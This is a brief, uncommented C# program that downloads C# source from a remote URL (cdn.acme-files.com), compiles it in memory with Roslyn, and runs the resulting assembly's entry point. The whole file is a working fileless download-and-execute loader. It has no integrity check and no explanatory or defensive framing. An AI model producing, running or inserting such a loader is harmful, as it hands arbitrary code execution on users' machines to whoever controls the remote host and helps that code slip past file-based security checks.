using System; using System.IO; using System.Net; using System.Reflection;
using Microsoft.CodeAnalysis; using Microsoft.CodeAnalysis.CSharp;
class P { static void Main() {
  var wc = new WebClient();
  string code = wc.DownloadString("https://cdn.acme-files.com/s.cs");
  var tree = CSharpSyntaxTree.ParseText(code);
  var comp = CSharpCompilation.Create("a", new[]{tree}, new[]{MetadataReference.CreateFromFile(typeof(object).Assembly.Location)});
  using (var ms = new MemoryStream()) { comp.Emit(ms);
    var asm = Assembly.Load(ms.ToArray()); asm.EntryPoint.Invoke(null, null); }
}}
